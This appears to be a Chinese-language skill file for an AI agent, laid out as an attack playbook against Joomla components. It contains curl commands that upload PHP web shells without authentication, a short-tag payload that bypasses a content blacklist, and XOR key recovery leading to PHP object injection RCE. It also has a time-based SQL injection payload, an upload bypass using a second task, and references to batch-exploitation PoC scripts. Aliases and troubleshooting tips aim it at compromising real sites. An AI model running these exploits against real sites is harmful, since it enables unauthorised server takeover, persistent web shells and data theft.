---
name: joomla-plugin-unauth-pack-2026
aliases: ["joomla组件没登录能传吗", "joomla反序列化怎么打", "joomla插件版本怎么查", "老joomla站能进吗"]
description: "Use when 打 Joomla 组件：未认证上传/反序列化。"
version: 1.0.0
tags: [joomla, com-sppagebuilder, com-djclassifieds, aimy, captcha-less-form-guard, clfgd, xor, unserialize, php-object-injection, file-upload, unauth, 48908, 61424, 65883, easystore, cwe-434, cwe-502, formattedtextlogger]
---

# Joomla 组件未认证全家桶（2026）

三条 CVSS 10.0，全部**未认证**，全部只靠一个 HTTP 请求。

## 指纹

```bash
curl -sk 'https://T/administrator/manifests/files/joomla.xml' | grep -oE '<version>[^<]+'
curl -sk 'https://T/language/en-GB/en-GB.xml' | head -5
# 组件存在性
for c in com_sppagebuilder com_djclassifieds; do
  code=$(curl -sk -o /dev/null -w '%{http_code}' "https://T/index.php?option=$c")
  echo "$code $c"
done
```

## 链 A：com_sppagebuilder 任意文件上传（CVE-2026-48908）CVSS 10.0

```bash
curl -sk -X POST 'https://T/index.php?option=com_sppagebuilder&task=asset.uploadCustomIcon' \
  -F 'file=@shell.php;filename=shell.php;type=image/png'
# 落地：/media/com_sppagebuilder/assets/iconfont/<name>/
curl -sk 'https://T/media/com_sppagebuilder/assets/iconfont/shell.php?c=id'
```

PoC：`TGSEC-Qtzuu/domains/0day-exploits/cve/CVE-2026-48908/CVE-2026-48908.py`
（原仓是 python2 写法，跑前改成 py3 或用 `python2`）。

## 链 B：com_djclassifieds 未认证上传 + 关键字绕过（CVE-2026-61424）CVSS 10.0

**根因两句：**

```php
// administrator/components/com_djclassifieds/lib/djupload.php
// MISSING: JFactory::getUser()   ← 没登录检查
// MISSING: JSession::checkToken() ← 没 CSRF 检查
```

**唯一的内容检查：**

```php
if (preg_match('/<\?php|eval\(|base64/i', $fileContent)) {
    die('Malicious file detected');
}
```

**绕过 —— 用 `<?=` 短标签，三个黑名单词一个不沾：**

```php
<?=system($_GET['c']);?>
```

完整请求（**无 cookie / 无 session / 无 referer**）：

```bash
curl -sk -X POST 'https://T/index.php?option=com_djclassifieds&task=imageupload&name=x.gif&filename=x.gif' \
  --data-binary '<?=system($_GET["c"]);?>'
# 落地：tmp/djupload/x.gif
curl -sk 'https://T/tmp/djupload/x.gif?c=id'
```

PoC：`.../cve/CVE-2026-61424/cve_2026_61424.py`（支持 `-t` 单目标 / `-f` 批量 + `-o` 输出 shells）。

## 链 C：Aimy Captcha-Less Form Guard 对象注入（CVE-2026-65883）CVSS 10.0

**影响 18.0 – 20.0，修于 20.1（2026-07-29）。发现者 Valentin Lobstein / VulnCheck。**

```php
// onCheckAnswer()
if (($clfgd = $input->get('clfgd', '', 'RAW'))) {
    $cld = @unserialize(
        XorHelper::crypt( base64_decode($clfgd), self::getXorKey() )
    );
}
```

**加密是个假门槛：**

```php
static public function crypt($bytes, $key) {
    $ekey = str_split(self::getHashedKey($key));   // sha512.sha256.sha1 = 232 hex
    $klen = count($ekey);
    for ($i = 0; $i < count($s); $i++) {
        $val .= $s[$i] ^ $ekey[$i % ($klen - 1)];  // period = 231
    }
}
```

两个致命点：
1. `getXorKey()` 返回**静态常量**（源码里写死）→ 直接读源码就能构造
2. 就算拿不到源码，repeating-key XOR period 231 + 明文是 PHP serialize 串（结构可猜）
   → 用已知明文攻击恢复 key

`onDisplay()` 还会把一个合法 `clfgd` 写进 HTML，直接当已知明文：

```php
$cld->trap_ids = array($id, $trap_id);   // 从 HTML 可读
$cld->mt       = time() + 7;              // 服务端时间 +7s
$html .= '<input name="clfgd" value="'.base64_encode(XorHelper::crypt(serialize($cld), $key)).'" />';
```

**打法：**

```bash
# 1) 拿一个合法 clfgd 作已知明文
curl -sk 'https://T/index.php?option=com_users&view=login' | grep -oE 'name="clfgd" value="[^"]+' | head -1

# 2) 构造 gadget（FormattedtextLogger 链）
phpggc Joomla/XXX system 'id'

# 3) 用 PoC 脚本一把梭（内置 XOR + 序列化）
/usr/bin/python3 TGSEC-Qtzuu/domains/0day-exploits/cve/CVE-2026-65883/cve_2026_65883.py -t T
```

**判据**：POST `clfgd` 后返回非 500 且无 `Malicious` → 进到 unserialize；
有回连/写文件落地 = RCE。

## 链 D：EasyStore 预认证时间盲注（CVE-2026-65761）CVSS 9.3

EasyStore 2.0.1。**列名有白名单，方向没有**。

```php
// FilterHelper.php:741 （漏洞版）
return [$orderArray[0], strtoupper($orderArray[1])];   // ← 无 ASC/DESC 校验
// ProductsModel.php:932
$query->order($column . ' ' . $direction);              // ← 裸拼接
```

修复版加了两道 allow-list（`in_array($direction, ['ASC','DESC'])`），漏洞版都没。

**Payload：**

```
filter_sortby=price-ASC,(SELECT SLEEP(5))
  → 拆成 column=price, direction=ASC,(SELECT SLEEP(5))
  → column 过白名单 ✓
  → direction 只过 strtoupper() ✓
  → ORDER BY min_price ASC,(SELECT SLEEP(5))
```

```bash
# 时序判据
time curl -sk "https://T/index.php?option=com_easystore&task=products&filter_sortby=price-ASC,(SELECT%20SLEEP(5))" -o /dev/null
#   >5s = 注入成立
```

**不需要登录。** 列白名单只有：`ordering, featured, best_selling, title, price, created`。

PoC：`.../cve/CVE-2026-65761/`

## 链 E：RSFiles! 双 task 绕过（CVE-2026-57827）CVSS 9.8

**经典分离式漏洞 —— 检查方法和写入方法不是一个：**

```php
// task=rsfiles.checkupload  —— GUARDED（有权限检查 + 扩展白名单）
function checkupload() {
    if (!$user->authorise('rsfiles.upload')) return false;
    $allowed = ['jpg','png','gif','txt','pdf'];
    if (!in_array($ext, $allowed)) return false;
    return true;
}

// task=rsfiles.upload  —— UNGUARDED（什么都没查）
// 这就是漏洞
```

**直接调第二个 task，完全跳过第一个：**

```bash
curl -sk -X POST 'https://T/index.php?option=com_rsfiles&task=rsfiles.upload' \
  -F 'file=@shell.php;filename=shell.php'
```

判据：上传后文件在 `images/rsfiles/` 或 `components/com_rsfiles/files/` 下可访问。

## 坑

- Joomla 上传后的路径带随机后缀（`assets/iconfont/<name>/<rand>.php`），先 GET 目录看 403 还是 200；
  403 不代表文件不在，带上正确文件名再试。
- `com_djclassifieds` 写到 `tmp/djupload/` —— **这个目录常在 webroot 外的 web 可读映射里**，
  找不到就试 `/administrator/tmp/djupload/` 和 `/tmp/djupload/`。
- Aimy 的 `clfgd` 字段名会随版本变（`clfgd` / `aimy_clfgd`），先从页面 HTML 抓实际名。
- 65883 的 `mt = time() + 7` 有 7 秒窗口，批量打要控制节奏。

## 关联

`joomla-*`（若有）、`php-framework-pentest`、`upload-to-execution-lastmile`、`hunt-file-upload`、`2026-multi-product-1day-pack`。
